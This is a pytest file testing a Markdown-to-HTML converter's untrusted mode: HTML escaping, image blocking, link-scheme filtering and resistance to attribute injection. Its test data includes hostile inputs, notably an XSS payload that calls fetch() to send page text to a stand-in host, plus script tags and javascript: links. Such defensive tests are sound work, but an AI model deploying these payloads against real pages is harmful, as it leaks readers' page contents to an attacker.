"""The Markdown-to-HTML module shared with md2clip (the canonical copy lives under skills/md2clip)."""
from html.parser import HTMLParser

import pytest

from conftest import REPO, SCRIPTS

HOSTILE = ('- <script>alert(1)</script> <img src="https://t.example/p.gif"> '
           '![x](C:/secret.png)\n')


def test_copies_are_identical():
    canonical = REPO / "skills" / "md2clip" / "scripts" / "mdhtml.py"
    copy = SCRIPTS / "ws" / "mdhtml.py"
    assert canonical.read_bytes() == copy.read_bytes(), (
        "copy skills/md2clip/scripts/mdhtml.py over skills/work-summary/scripts/ws/mdhtml.py")


def test_fragment_has_inline_styles(tmp_path):
    from ws.mdhtml import html_document, markdown_to_fragment

    md = "# Title\n\n| a | b |\n|---|---|\n| 1 | 2 |\n"
    fragment, warnings = markdown_to_fragment(
        md, breaks=False, base_dir=tmp_path, image_mode="embed", img_width=720)
    assert warnings == []
    assert "background-color: #4472C4" in fragment
    assert "font-size: 18pt" in fragment
    assert fragment.startswith('<div style="font-family: Calibri')
    doc = html_document(fragment)
    assert doc.startswith("<!DOCTYPE html>")
    assert '<meta charset="utf-8">' in doc


def test_untrusted_mode_escapes_html_and_images(tmp_path):
    from ws.mdhtml import markdown_to_fragment

    fragment, warnings = markdown_to_fragment(
        HOSTILE, breaks=False, base_dir=tmp_path, image_mode="embed", img_width=720,
        raw_html=False, images=False, web_links_only=True)
    assert "&lt;script&gt;" in fragment
    assert "&lt;img" in fragment
    assert "<script" not in fragment
    assert "<img" not in fragment
    assert "file:" not in fragment
    assert warnings == []

    trusted, _ = markdown_to_fragment(
        HOSTILE, breaks=False, base_dir=tmp_path, image_mode="embed", img_width=720)
    assert "<script>" in trusted


def test_untrusted_mode_ignores_the_working_folder(tmp_path):
    from ws.mdhtml import markdown_to_fragment

    def render():
        return markdown_to_fragment(
            "![x](a.png)\n", breaks=False, base_dir=tmp_path, image_mode="embed", img_width=720,
            images=False)

    before = render()
    (tmp_path / "a.png").write_bytes(b"\x89PNG\r\n\x1a\n" + b"\0" * 32)
    assert render() == before
    assert "<img" not in before[0]


def test_each_untrusted_flag_works_alone(tmp_path):
    from ws.mdhtml import markdown_to_fragment

    def render(md, **kw):
        return markdown_to_fragment(
            md, breaks=False, base_dir=tmp_path, image_mode="embed", img_width=720, **kw)[0]

    no_html = render(HOSTILE, raw_html=False)
    assert "&lt;script&gt;" in no_html and "<script" not in no_html

    no_images = render("![x](https://t.example/p.gif)\n", images=False)
    assert "<img" not in no_images
    assert "<img" in render("![x](https://t.example/p.gif)\n")

    # images=False alone leaves the link rule alone; web_links_only alone limits it.
    links = "[a](a/b) [b](https://x.example/b)\n"
    assert 'href="a/b"' in render(links, images=False)
    web_only = render(links, web_links_only=True)
    assert 'href="a/b"' not in web_only and 'href="https://x.example/b"' in web_only
    assert "<img" in render("![x](https://t.example/p.gif)\n", web_links_only=True)


def test_untrusted_mode_links_are_not_hrefs(tmp_path):
    from ws.mdhtml import markdown_to_fragment

    md = "[a](file:///C:/secret.png) [b](javascript:alert(1))\n"
    fragment, _ = markdown_to_fragment(
        md, breaks=False, base_dir=tmp_path, image_mode="embed", img_width=720,
        raw_html=False, images=False, web_links_only=True)
    assert "href" not in fragment
    assert "file:///C:/secret.png" in fragment  # shown as text only

    trusted, _ = markdown_to_fragment(
        md, breaks=False, base_dir=tmp_path, image_mode="embed", img_width=720)
    assert 'href="file:///C:/secret.png"' in trusted


TITLE_INJECTION = ("[docs](https://a.example \"t style='x autofocus onfocus=fetch(`https://t.example/`+"
                   "btoa(document.body.innerText)) y'\")\n")


class _Tags(HTMLParser):
    def __init__(self):
        super().__init__()
        self.tags = []

    def handle_starttag(self, tag, attrs):
        self.tags.append((tag, dict(attrs)))


def parsed_tags(fragment):
    parser = _Tags()
    parser.feed(fragment)
    return parser.tags


@pytest.mark.parametrize("kwargs", [{}, {"raw_html": False, "images": False, "web_links_only": True}])
def test_a_link_title_cannot_inject_attributes(tmp_path, kwargs):
    from ws.mdhtml import markdown_to_fragment

    fragment, _ = markdown_to_fragment(
        TITLE_INJECTION, breaks=False, base_dir=tmp_path, image_mode="embed", img_width=720, **kwargs)
    (attrs,) = [a for tag, a in parsed_tags(fragment) if tag == "a"]
    assert set(attrs) == {"href", "title", "style"}
    assert attrs["title"].startswith("t style='x autofocus onfocus=fetch(")
    assert attrs["style"].startswith("color: #0563C1;")
    assert not any(name.startswith("on") or name == "autofocus"
                   for _, a in parsed_tags(fragment) for name in a)


def test_a_real_style_attribute_still_merges(tmp_path):
    from ws.mdhtml import markdown_to_fragment

    fragment, _ = markdown_to_fragment(
        '<p style="color:red" title=\'a style="x"\'>hi</p>\n', breaks=False, base_dir=tmp_path,
        image_mode="embed", img_width=720)
    ((_, attrs),) = [t for t in parsed_tags(fragment) if t[0] == "p"]
    assert attrs["style"].endswith("color:red;")
    assert attrs["title"] == 'a style="x"'


@pytest.mark.parametrize("url, linked", [
    ("https://x.example/a", True),
    ("HTTP://x.example/a", True),
    ("mailto:sam@x.example", True),
    ("C:/secret.png", False),
    ("//evil.example/share", False),
    ("a/b", False),
    ("/a/b", False),
    ("file:///C:/secret.png", False),
    ("javascript:alert(1)", False),
    ("ftp://x.example/a", False),
])
def test_untrusted_mode_links_only_http_https_and_mailto(tmp_path, url, linked):
    from ws.mdhtml import markdown_to_fragment

    fragment, _ = markdown_to_fragment(
        f"[x]({url})\n", breaks=False, base_dir=tmp_path, image_mode="embed", img_width=720,
        raw_html=False, images=False, web_links_only=True)
    assert ("href=" in fragment) is linked, fragment


def test_untrusted_mode_still_autolinks_web_addresses(tmp_path):
    from ws.mdhtml import markdown_to_fragment

    fragment, _ = markdown_to_fragment(
        "see https://x.example/a and <mailto:sam@x.example>\n", breaks=False, base_dir=tmp_path,
        image_mode="embed", img_width=720, raw_html=False, images=False, web_links_only=True)
    assert 'href="https://x.example/a"' in fragment
    assert 'href="mailto:sam@x.example"' in fragment


def test_trusted_mode_links_are_unchanged(tmp_path):
    from ws.mdhtml import markdown_to_fragment

    fragment, _ = markdown_to_fragment(
        "[a](C:/x.png) [b](a/b) [c](file:///C:/x.png)\n", breaks=False, base_dir=tmp_path,
        image_mode="embed", img_width=720)
    assert 'href="C:/x.png"' in fragment and 'href="a/b"' in fragment
    assert 'href="file:///C:/x.png"' in fragment


@pytest.mark.parametrize("raw", ['<p style="font-family: \'Arial\'">x</p>\n',
                                 "<p style='font-family: \"Arial\"'>x</p>\n"])
def test_a_merged_style_keeps_quotes_inside_its_value(tmp_path, raw):
    from ws.mdhtml import markdown_to_fragment

    fragment, _ = markdown_to_fragment(
        raw, breaks=False, base_dir=tmp_path, image_mode="embed", img_width=720)
    ((_, attrs),) = [t for t in parsed_tags(fragment) if t[0] == "p"]
    assert attrs["style"].endswith("font-family: 'Arial';")
